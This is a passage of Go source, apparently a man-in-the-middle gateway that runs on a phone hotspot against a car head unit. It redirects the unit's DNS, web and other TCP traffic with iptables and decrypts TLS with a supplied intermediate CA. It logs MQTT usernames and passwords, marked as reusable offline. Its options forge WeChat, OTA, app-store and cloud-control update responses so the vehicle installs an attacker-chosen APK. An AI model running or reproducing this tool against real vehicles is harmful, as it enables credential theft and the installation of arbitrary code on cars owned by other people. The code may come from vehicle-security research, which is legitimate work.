					logf("透传失败 %s:%d : %v", dstIP, dstPort, err)
					c.Close()
					return
				}
				go func() { io.Copy(up, br); up.Close() }()
				io.Copy(c, up)
				c.Close()
			}
		}(c)
	}
}

// ---------------------------------------------------------------------------
// MQTT（车机到 broker 的私有推送通道，通常 9000）
// 目标：抓 CONNECT 里的 clientId / username / password，然后原样转发不断链
// ---------------------------------------------------------------------------

func mqttRL(n int) []byte {
	var out []byte
	for {
		b := byte(n % 128)
		n /= 128
		if n > 0 {
			b |= 0x80
		}
		out = append(out, b)
		if n == 0 {
			return out
		}
	}
}

func handleMQTT(c net.Conn, br *bufio.Reader, dstIP string, dstPort int) {
	head, err := br.ReadByte()
	if err != nil {
		c.Close()
		return
	}
	mult, rl := 1, 0
	for i := 0; i < 4; i++ {
		b, err := br.ReadByte()
		if err != nil {
			c.Close()
			return
		}
		rl += int(b&0x7f) * mult
		if b&0x80 == 0 {
			break
		}
		mult *= 128
	}
	if rl <= 0 || rl > 65535 {
		logf("MQTT %s:%d remaining length 异常 %d", dstIP, dstPort, rl)
		c.Close()
		return
	}
	buf := make([]byte, rl)
	if _, err := io.ReadFull(br, buf); err != nil {
		c.Close()
		return
	}

	pos := 0
	rdStr := func() string {
		if pos+2 > len(buf) {
			return ""
		}
		n := int(buf[pos])<<8 | int(buf[pos+1])
		pos += 2
		if n < 0 || pos+n > len(buf) {
			return ""
		}
		v := string(buf[pos : pos+n])
		pos += n
		return v
	}
	skipVarint := func() {
		m, l := 1, 0
		for i := 0; i < 4 && pos < len(buf); i++ {
			b := buf[pos]
			pos++
			l += int(b&0x7f) * m
			if b&0x80 == 0 {
				break
			}
			m *= 128
		}
		pos += l
		if pos > len(buf) {
			pos = len(buf)
		}
	}

	proto := rdStr()
	var level, flags byte
	if pos < len(buf) {
		level = buf[pos]
		pos++
	}
	if pos < len(buf) {
		flags = buf[pos]
		pos++
	}
	var keepalive int
	if pos+2 <= len(buf) {
		keepalive = int(buf[pos])<<8 | int(buf[pos+1])
		pos += 2
	}
	if level == 5 {
		skipVarint() // connect properties
	}
	clientID := rdStr()
	if flags&0x04 != 0 { // will
		if level == 5 {
			skipVarint()
		}
		rdStr() // will topic
		rdStr() // will payload
	}
	username := ""
	if flags&0x80 != 0 {
		username = rdStr()
	}
	password := ""
	if flags&0x40 != 0 {
		password = rdStr()
	}

	logf("════ MQTT CONNECT %s:%d", dstIP, dstPort)
	logf("      协议=%s v%d  keepalive=%d  cleanSession=%v", proto, level, keepalive, flags&0x02 != 0)
	logf("      clientId = %s", clientID)
	logf("      username = %s", username)
	logf("      password = %s", password)
	if password != "" {
		logf("      password(hex) = %x", password)
	}
	if username != "" || password != "" {
		logf("      ★ 凭据已获取，可离线复用")
	}

	up, err := net.Dial("tcp", net.JoinHostPort(dstIP, strconv.Itoa(dstPort)))
	if err != nil {
		logf("      MQTT 上游连接失败: %v", err)
		c.Close()
		return
	}
	frame := append([]byte{head}, mqttRL(rl)...)
	frame = append(frame, buf...)
	if _, err := up.Write(frame); err != nil {
		up.Close()
		c.Close()
		return
	}
	go func() { pumpMQTT(up, bufio.NewReader(c), "C→S"); up.Close() }()
	pumpMQTT(c, bufio.NewReader(up), "S→C")
	c.Close()
}

// pumpMQTT 边转发边解析 MQTT 帧，只记录类型与主题（含订阅/发布）
func pumpMQTT(dst io.Writer, src *bufio.Reader, dir string) {
	for {
		h, err := src.ReadByte()
		if err != nil {
			return
		}
		mult, rl := 1, 0
		var rlb []byte
		for i := 0; i < 4; i++ {
			b, err := src.ReadByte()
			if err != nil {
				return
			}
			rlb = append(rlb, b)
			rl += int(b&0x7f) * mult
			if b&0x80 == 0 {
				break
			}
			mult *= 128
		}
		body := make([]byte, 0, rl)
		if rl > 0 {
			body = make([]byte, rl)
			if _, err := io.ReadFull(src, body); err != nil {
				return
			}
		}
		frame := append([]byte{h}, rlb...)
		frame = append(frame, body...)
		if _, err := dst.Write(frame); err != nil {
			return
		}
		typ := h >> 4
		switch typ {
		case 3: // PUBLISH
			pos := 0
			if pos+2 > len(body) {
				break
			}
			n := int(body[pos])<<8 | int(body[pos+1])
			pos += 2
			if pos+n > len(body) {
				break
			}
			topic := string(body[pos : pos+n])
			pos += n
			qos := (h >> 1) & 3
			if qos > 0 && pos+2 <= len(body) {
				pos += 2
			}
			logf("MQTT[%s] PUBLISH topic=%s payload=%dB", dir, topic, len(body)-pos)
			if payload := body[pos:]; len(payload) > 0 {
				if f := saveMQTTPayload(dir, topic, payload); f != "" {
					if printable(payload) {
						logf("      MQTT-BODY %s", trunc(string(maybeGunzip(payload)), 3000))
					} else {
						logf("      MQTT-BODY(hex) %x", payload[:min(len(payload), 256)])
					}
					logf("      MQTT-BODY 落盘 → %s", f)
				}
			}
		case 8: // SUBSCRIBE
			pos := 2
			for pos+2 <= len(body) {
				n := int(body[pos])<<8 | int(body[pos+1])
				pos += 2
				if pos+n > len(body) {
					break
				}
				logf("MQTT[%s] SUBSCRIBE %s", dir, string(body[pos:pos+n]))
				pos += n
				if pos < len(body) {
					pos++ // qos
				}
			}
		case 12: // PINGREQ
			// 静默
		}
	}
}

// ---------------------------------------------------------------------------
// iptables
// ---------------------------------------------------------------------------

func iptables(args ...string) error {
	// -w 15：等 xtables 锁（热点/系统 tethering 同时在改规则时会短暂占锁）
	full := append([]string{"-w", "15"}, args...)
	out, err := exec.Command("iptables", full...).CombinedOutput()
	if err != nil {
		return fmt.Errorf("iptables %s: %v (%s)", strings.Join(args, " "), err, strings.TrimSpace(string(out)))
	}
	return nil
}

func setupIptables() error {
	iface := cfg.apIface
	rules := [][]string{
		{"-t", "nat", "-A", "PREROUTING", "-i", iface, "-p", "udp", "--dport", "53", "-j", "REDIRECT", "--to-ports", strconv.Itoa(cfg.dnsPort)},
		{"-t", "nat", "-A", "PREROUTING", "-i", iface, "-p", "tcp", "--dport", "80", "-j", "REDIRECT", "--to-ports", strconv.Itoa(cfg.httpPort)},
		{"-t", "nat", "-A", "PREROUTING", "-i", iface, "-p", "tcp", "--dport", "443", "-j", "REDIRECT", "--to-ports", strconv.Itoa(cfg.httpsPort)},
	}
	// 额外端口：全部或指定列表，统一导到 catchPort 做协议嗅探
	if cfg.catchAll {
		rules = append(rules, []string{"-t", "nat", "-A", "PREROUTING", "-i", iface, "-p", "tcp",
			"-j", "REDIRECT", "--to-ports", strconv.Itoa(cfg.catchPort)})
	} else {
		for _, p := range cfg.catchPorts {
			rules = append(rules, []string{"-t", "nat", "-A", "PREROUTING", "-i", iface, "-p", "tcp",
				"--dport", strconv.Itoa(p), "-j", "REDIRECT", "--to-ports", strconv.Itoa(cfg.catchPort)})
		}
	}
	teardownIptables() // 先清后加，避免重复
	for _, r := range rules {
		if err := iptables(r...); err != nil {
			return err
		}
		logf("iptables %s", strings.Join(r, " "))
	}
	return nil
}

func teardownIptables() {
	iface := cfg.apIface
	rules := [][]string{
		{"-t", "nat", "-D", "PREROUTING", "-i", iface, "-p", "udp", "--dport", "53", "-j", "REDIRECT", "--to-ports", strconv.Itoa(cfg.dnsPort)},
		{"-t", "nat", "-D", "PREROUTING", "-i", iface, "-p", "tcp", "--dport", "80", "-j", "REDIRECT", "--to-ports", strconv.Itoa(cfg.httpPort)},
		{"-t", "nat", "-D", "PREROUTING", "-i", iface, "-p", "tcp", "--dport", "443", "-j", "REDIRECT", "--to-ports", strconv.Itoa(cfg.httpsPort)},
	}
	if cfg.catchAll {
		rules = append(rules, []string{"-t", "nat", "-D", "PREROUTING", "-i", iface, "-p", "tcp",
			"-j", "REDIRECT", "--to-ports", strconv.Itoa(cfg.catchPort)})
	} else {
		for _, p := range cfg.catchPorts {
			rules = append(rules, []string{"-t", "nat", "-D", "PREROUTING", "-i", iface, "-p", "tcp",
				"--dport", strconv.Itoa(p), "-j", "REDIRECT", "--to-ports", strconv.Itoa(cfg.catchPort)})
		}
	}
	for _, r := range rules {
		exec.Command("iptables", append([]string{"-w", "15"}, r...)...).Run()
	}
}

func detectApIface() string {
	// 已知热点接口名优先（不同厂商差异很大）
	for _, n := range []string{"ap0", "wlan1", "swlan0", "softap0", "wlan2", "ap1"} {
		out, err := exec.Command("sh", "-c",
			fmt.Sprintf(`ip -o -4 addr show %s 2>/dev/null | wc -l`, n)).Output()
		if err == nil && strings.TrimSpace(string(out)) != "0" {
			return n
		}
	}
	// 退化：任何有 IPv4 且不是已知上行接口的
	out, err := exec.Command("sh", "-c",
		`ip -o -4 addr show 2>/dev/null | awk '$2 !~ /^(lo|wlan0|rmnet|ccmni|dummy|p2p)/ {print $2}' | head -1`).Output()
	if err != nil {
		return ""
	}
	return strings.TrimSpace(string(out))
}

func gatewayIP() net.IP {
	out, err := exec.Command("sh", "-c",
		fmt.Sprintf(`ip -o -4 addr show %s 2>/dev/null | awk '{print $4}' | cut -d/ -f1 | head -1`, cfg.apIface)).Output()
	if err == nil {
		if ip := net.ParseIP(strings.TrimSpace(string(out))); ip != nil {
			return ip
		}
	}
	// 兜底：取第一个非 loopback 的 IPv4
	out2, err2 := exec.Command("sh", "-c",
		`ip -o -4 addr show 2>/dev/null | awk '$2!="lo"{print $4}' | cut -d/ -f1 | head -1`).Output()
	if err2 == nil {
		if ip := net.ParseIP(strings.TrimSpace(string(out2))); ip != nil {
			return ip
		}
	}
	return net.IPv4(192, 168, 43, 1)
}

// ---------------------------------------------------------------------------
// main
// ---------------------------------------------------------------------------

func main() {
	var (
		setupOnly      = flag.Bool("setup", false, "配置 iptables 并启动")
		teardown       = flag.Bool("teardown", false, "仅清理 iptables")
		noipt          = flag.Bool("noipt", false, "不配置 iptables（仅本地测试，配合 adb forward）")
		inject         = flag.Bool("inject", false, "伪造微信更新清单，指向 -apk 指定的文件")
		apkPath        = flag.String("apk", "", "要下发的 APK 绝对路径")
		apkMD5         = flag.String("apkmd5", "", "APK 的 md5；留空则自动计算")
		hijackArg      = flag.String("hijack", "", "逗号分隔的劫持域名，留空用内置列表")
		injectCloudres = flag.Bool("inject-cloudres", false, "注入腾讯云控四个 check 接口（默认只改 postAction 做判别）")
		injectItems    = flag.Bool("inject-items", false, "同时往 configList/resList 塞一项（配合 -inject-cloudres）")
		wwwDir         = flag.String("www", "", "下发目录：/__apk/<名> 与 /__file/<名> 都从该目录取文件")
		sotaURLArg     = flag.String("sota-url", "", "sota 注入的下发地址（留空用内置）")
		sotaMD5Arg     = flag.String("sota-md5", "", "sota 注入的 md5（留空用内置）")
		sotaMsgArg     = flag.String("sota-msg", "has package", "sota 注入的 message 值")
		sotaSizeArg    = flag.Int64("sota-size", 0, "sota 注入的 size（留空用内置）")
		sotaOracleArg  = flag.String("sota-oracle", "", "类型混淆探测：逗号分隔的候选字段名，每个填入字符串 \"x\"")
		injectStoreArg = flag.Bool("inject-store", false, "伪造商店 module_list（首次放行记真实响应）")
		injectApkArg   = flag.Bool("inject-apk", false, "伪造 checkApkUpgrade 返回『有包』（首次放行记真实响应）")
		injectSotaArg  = flag.Bool("inject-sota", false, "伪造 sota/1.0/check 返回『有包』，url 指向不存在的路径（安全探测字段名）")
	sotaApkArg     = flag.String("sota-apk", "", "www 目录里的 APK 文件名：按真实模型生成『已安装应用有更新』条目（配合 -inject-sota）")
	sotaShapeArg   = flag.String("sota-shape-file", "", "每次请求读该文件决定 sota data 形状：array|object|string|top（改文件即生效，无需重启）")
	sotaTargetArg  = flag.String("sota-target", "com.ftms.car23mm", "伪装成哪个已安装应用的更新（须在车机上报的 app_version_list 里）")
		postTypeArg    = flag.Int("post-type", 1, "云控 postAction.type 取值（0=无动作 1=询问重启 2/3/4=其他）")
		dumpArg        = flag.String("dump", "", "逗号分隔域名：命中则完整打印请求头与请求体（全量捕获）；* 表示全部域名")
		carcfgArg      = flag.String("carcfg", "", "注入车型云配置：该文件作为 car_cloud_config.json 下发（改写 channelId）")
		catchArg       = flag.String("catch", "", "额外劫持的 TCP 端口：all 或逗号分隔（如 9000,8080）；非 TLS 自动透传")
		forcedPassArg  = flag.String("passthrough", "", "逗号分隔域名后缀：从一开始就原样透传、不解密（证书固定站点 / 自己电脑依赖的域名）")
		blockArg       = flag.String("block", "", "逗号分隔的域名：命中则直接返回 502（用于卡住微信登录）")
		wechatXML      = flag.String("wechat-xml", "", "伪造微信车载更新清单：用该文件内容替换 /weixin/android/car/**/update.xml 的响应")
		caName         = flag.String("ca", "", "要使用的中间 CA 名称（-ca-file 文件里的键名）")
	caFile         = flag.String("ca-file", "", "中间 CA 材料文件（JSON，格式见 cas_data.go）；本仓库不附带任何私钥")
		iface          = flag.String("iface", "", "热点接口，留空自动探测")
		logPath        = flag.String("log", "/data/local/tmp/gateway.log", "日志文件")
	)
	flag.Parse()

	// -pagehosts 覆盖默认的「页面替换」域名列表
	if v := strings.TrimSpace(*pageHostsArg); v != "" {
		var list []string
		for _, x := range strings.Split(v, ",") {
			if x = strings.ToLower(strings.TrimSpace(x)); x != "" {
				list = append(list, x)
			}
		}
		if len(list) > 0 {
			pageHosts = list
		}
	}

	cfg = config{
		apIface:   *iface,
		dnsPort:   15353,
		httpPort:  8080,
		httpsPort: 8443,
		upstream:  "223.5.5.5",
		hijack: []string{
			"dldir1.qq.com",
			"toyota23mm-ota.desaysv-iov.com",
			"*.autoai.com",
			"*.map.qq.com",
			"carserver.ftmc.cn",
		},
		observe:        !*setupOnly && !*teardown,
		logPath:        *logPath,
		inject:         *inject,
		apkPath:        *apkPath,
		apkMD5:         *apkMD5,
		injectCloudres: *injectCloudres,
		injectItems:    *injectItems,
		wwwDir:         *wwwDir,
		wechatXML:      *wechatXML,
		postType:       *postTypeArg,
		injectSota:     *injectSotaArg,
		injectApk:      *injectApkArg,
		injectStore:    *injectStoreArg,
		sotaOracle:     *sotaOracleArg,
		sotaURL:        *sotaURLArg,
		sotaMD5:        *sotaMD5Arg,
		sotaSize:       *sotaSizeArg,
		sotaMsg:        *sotaMsgArg,
		sotaApk:        *sotaApkArg,
		sotaTarget:     *sotaTargetArg,
		sotaShapeFile:  *sotaShapeArg,
		carcfgPath:     *carcfgArg,
		catchPort:      18443,
	}
	for _, s := range strings.Split(*forcedPassArg, ",") {
		if s = strings.ToLower(strings.TrimSpace(s)); s != "" {
			bypassForced = append(bypassForced, s)
		}
	}
	if len(bypassForced) > 0 {
		logf("强制透传（不解密）：%s", strings.Join(bypassForced, ", "))
	}
	// 计算注入文件摘要（云控按 fileSha256 校验）
	if b, err := os.ReadFile(cfg.apkPath); err == nil {
		h := sha256.Sum256(b)
		cfg.apkSHA = hex.EncodeToString(h[:])
		cfg.apkSize = int64(len(b))
	}
	if cfg.carcfgPath != "" {
		if b, err := os.ReadFile(cfg.carcfgPath); err == nil {
			h := sha256.Sum256(b)
			cfg.carcfgSHA = hex.EncodeToString(h[:])
			cfg.carcfgSize = int64(len(b))
			logf("车型云配置 %s  %d 字节  sha256=%s", cfg.carcfgPath, cfg.carcfgSize, cfg.carcfgSHA[:16])
		} else {
			logf("读取车型云配置失败：%v", err)
		}
	}
	if *catchArg != "" {
		if strings.TrimSpace(*catchArg) == "all" {
			cfg.catchAll = true
			logf("额外劫持：全部 TCP 端口（80/443 仍走原 MITM 路径）")
		} else {
			for _, p := range strings.Split(*catchArg, ",") {
				if n, err := strconv.Atoi(strings.TrimSpace(p)); err == nil && n > 0 {
					cfg.catchPorts = append(cfg.catchPorts, n)
				}
			}
			logf("额外劫持端口：%v", cfg.catchPorts)
		}
	}
	if *dumpArg != "" {
		for _, h := range strings.Split(*dumpArg, ",") {
			if h = strings.TrimSpace(h); h != "" {
				cfg.dumpHosts = append(cfg.dumpHosts, strings.ToLower(h))
			}
		}
		logf("全量捕获取向 %d 个域名: %s", len(cfg.dumpHosts), strings.Join(cfg.dumpHosts, ", "))
	}
	if *blockArg != "" {
		for _, h := range strings.Split(*blockArg, ",") {
			if h = strings.TrimSpace(h); h != "" {
				cfg.blockHosts = append(cfg.blockHosts, strings.ToLower(h))
			}
		}
		logf("阻断域名 %d 个: %s", len(cfg.blockHosts), strings.Join(cfg.blockHosts, ", "))
	}
	if *hijackArg != "" {
		var hs []string
		for _, h := range strings.Split(*hijackArg, ",") {
			if h = strings.TrimSpace(h); h != "" {
				hs = append(hs, h)
			}
		}
		cfg.hijack = hs
	}
	if cfg.wwwDir != "" {
		pj := filepath.Join(cfg.wwwDir, "probe.json")
		if b, e := os.ReadFile(pj); e == nil {
			cfg.probeMD5 = md5HexBytes(b)
			sum := sha256.Sum256(b)
			cfg.probeSHA = hex.EncodeToString(sum[:])
			cfg.probeSize = int64(len(b))
			logf("探针配置 %s  md5=%s sha256=%s size=%d", pj,
				cfg.probeMD5[:12], cfg.probeSHA[:12], cfg.probeSize)
		}
	}
	if cfg.inject || (cfg.injectCloudres && cfg.injectItems) {
		if cfg.apkPath == "" {
			logf("-inject / -inject-items 需要同时指定 -apk")
			os.Exit(1)
		}
		if _, err := os.Stat(cfg.apkPath); err != nil {
			logf("APK 读不到：%v", err)
			os.Exit(1)
		}
		if cfg.apkMD5 == "" {
			sum, err := md5File(cfg.apkPath)
			if err != nil {
				logf("算 md5 失败：%v", err)
				os.Exit(1)
			}
			cfg.apkMD5 = sum
		}
		cfg.apkPkg = filepath.Base(cfg.apkPath)
		if st, e := os.Stat(cfg.apkPath); e == nil {
			cfg.apkSize = st.Size()
		}
		logf("注入模式：%s  md5=%s  size=%d", cfg.apkPath, cfg.apkMD5, cfg.apkSize)
	}

	// 无论是否 -inject，只要给了载荷文件就把 md5/size 算出来（注入响应依赖它们）
	if cfg.apkPath != "" && cfg.apkMD5 == "" {
		if sum, err := md5File(cfg.apkPath); err == nil {
			cfg.apkMD5 = sum
			if st, e := os.Stat(cfg.apkPath); e == nil {
				cfg.apkSize = st.Size()
			}
			logf("载荷就绪：%s  md5=%s  size=%d", filepath.Base(cfg.apkPath), cfg.apkMD5, cfg.apkSize)
		} else {
			logf("算载荷 md5 失败：%v（注入将带空 md5）", err)
		}
	}

	if cfg.apIface == "" {
		cfg.apIface = detectApIface()
	}
	if cfg.apIface == "" && !*noipt {
		logf("找不到热点接口。请先开启手机热点，或用 -iface ap0 指定；本地测试可加 -noipt")
		if !*teardown {
			os.Exit(1)
		}
	}
	if *noipt {
		cfg.apIface = "none"
	}
	cfg.apIface = strings.TrimSuffix(cfg.apIface, ":")
	logf("热点接口 %s   网关 %s", cfg.apIface, gatewayIP())

	if *teardown {
		teardownIptables()
		logf("iptables 已清理")
		return
	}

	if err := loadCasFile(*caFile); err != nil {
		logf("载入 CA 材料失败：%v", err)
		fmt.Fprintln(os.Stderr, "载入 CA 材料失败：", err)
		os.Exit(2)
	}
	auth, err := loadAuthority(*caName)
	if err != nil {
		logf("载入 CA 失败：%v", err)
		os.Exit(1)
	}
	initTransport()

	if !*noipt {
		if err := setupIptables(); err != nil {
			logf("配置 iptables 失败：%v", err)
			os.Exit(1)
		}
		defer teardownIptables()
	}

	go func() {
		if err := startDNS(gatewayIP()); err != nil {
			logf("DNS 启动失败：%v", err)
		}
	}()
	go func() {
		if err := startHTTP(auth); err != nil {
			logf("HTTP 启动失败：%v", err)
		}
	}()
	go func() {
		if err := startHTTPS(auth, *caName); err != nil {
			logf("TLS 启动失败：%v", err)
		}
	}()
	if cfg.catchAll || len(cfg.catchPorts) > 0 {
		go func() {
			if err := startCatchAll(auth); err != nil {
				logf("兜底监听启动失败：%v", err)
			}
		}()
	}

	logf("就绪。车机连上热点后即可；Ctrl-C 退出并清理规则")

	sig := make(chan os.Signal, 1)
	signal.Notify(sig, syscall.SIGINT, syscall.SIGTERM)
	<-sig
	logf("收到退出信号，清理中…")
	teardownIptables()
	time.Sleep(200 * time.Millisecond)
}

// 保持引用，避免未使用告警
var _ = sha256.Sum256
var _ = hex.EncodeToString
var _ = mrand.Int
var _ = binary.BigEndian

func min(a, b int) int {
	if a < b {
		return a
	}
	return b
}
